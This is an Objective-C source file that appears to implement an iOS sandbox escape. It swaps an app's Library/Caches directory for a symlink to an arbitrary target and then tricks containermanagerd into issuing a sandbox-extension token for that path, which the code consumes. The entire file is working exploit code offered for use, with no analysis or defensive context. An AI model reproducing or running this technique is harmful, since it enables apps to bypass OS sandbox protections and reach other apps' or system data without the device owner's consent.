//
//  worse_query.m
//  worse_query
//
//  Created by Taj C on 8/20/26.
//

#import <Foundation/Foundation.h>
#import <xpc/xpc.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/stat.h>
#include "worse_query.h"

#if __has_feature(objc_arc)
#define WQ_XPC_RELEASE(object) ((void)(object))
#else
#define WQ_XPC_RELEASE(object) xpc_release(object)
#endif

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// Remove symlink and restore Caches directory
static void clean_symlink_at_path(NSString *cachesPath) {
    if (cachesPath != nil) {
        NSFileManager *files = [NSFileManager defaultManager];
        [files removeItemAtPath:cachesPath error:nil];
        [files createDirectoryAtPath:cachesPath withIntermediateDirectories:NO attributes:nil error:nil];
    }
}

int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    if (!target || target.length == 0) return -255;

    NSFileManager *files = [NSFileManager defaultManager];
    NSString *caches = nil;
    uint64_t container_class = 7;
    NSString *container_id = group;

    // Check if an App Group container is accessible
    NSURL *groupRoot = nil;
    if (group && group.length > 0) {
        groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:group];
    }

    if (groupRoot) {
        // App Group route (class 7: MCMSharedDataContainer)
        caches = [[groupRoot URLByAppendingPathComponent:@"Library/Caches"] path];
        container_class = 7;
        container_id = group;
    } else {
        // App's own Data Container route (class 1: MCMDataContainer)
        // Works on all devices without requiring an App Group entitlement or profile!
        NSURL *appCachesURL = [[files URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask] firstObject];
        if (appCachesURL) {
            caches = [appCachesURL path];
            container_class = 1;
            container_id = [[NSBundle mainBundle] bundleIdentifier];
            if (!container_id || container_id.length == 0) {
                container_id = @"com.shashwath.gester";
            }
        }
    }

    if (!caches || caches.length == 0) {
        return -1; // Failed to locate any container caches
    }

    // Resolve containermanagerd symbols
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    void (*query_set_identifiers)(void *, xpc_object_t) = (void (*)(void *, xpc_object_t))dlsym(mgr, "container_query_set_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    if (!query_create || !query_set_class || !query_set_flags || !query_set_part ||
        !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2;
    }

    // Create container query
    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3;
    }

    query_set_class(query, container_class);
    xpc_object_t identifier = xpc_string_create(container_id.UTF8String);
    if (container_class == 7 && query_set_group_identifiers) {
        query_set_group_identifiers(query, identifier);
    } else if (query_set_identifiers) {
        query_set_identifiers(query, identifier);
    } else if (query_set_group_identifiers) {
        query_set_group_identifiers(query, identifier);
    }

    query_set_part(query, 3); // Part 3: Library/Caches

    if (alt_flags) {
        query_set_flags(query, 0x0000000800000000ULL);
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }

    // Replace Library/Caches with symlink to target
    unlink(caches.fileSystemRepresentation);
    [files removeItemAtPath:caches error:nil];
    if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        if (![files createSymbolicLinkAtPath:caches withDestinationPath:target error:nil]) {
            WQ_XPC_RELEASE(identifier);
            query_free(query);
            dlclose(mgr);
            clean_symlink_at_path(caches);
            return -4;
        }
    }

    // Dispatch query to containermanagerd
    void *result = query_get_single_result(query);
    if (!result) {
        WQ_XPC_RELEASE(identifier);
        query_free(query);
        dlclose(mgr);
        clean_symlink_at_path(caches);
        return -5;
    }

    char *token = copy_sandbox_token(result);
    if (!token) {
        WQ_XPC_RELEASE(identifier);
        query_free(query);
        dlclose(mgr);
        clean_symlink_at_path(caches);
        return -6;
    }

    // Consume sandbox extension
    int64_t handle = consume_extension(token);
    WQ_XPC_RELEASE(identifier);
    query_free(query);
    free(token);
    dlclose(mgr);
    clean_symlink_at_path(caches);

    return handle;
}

void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}
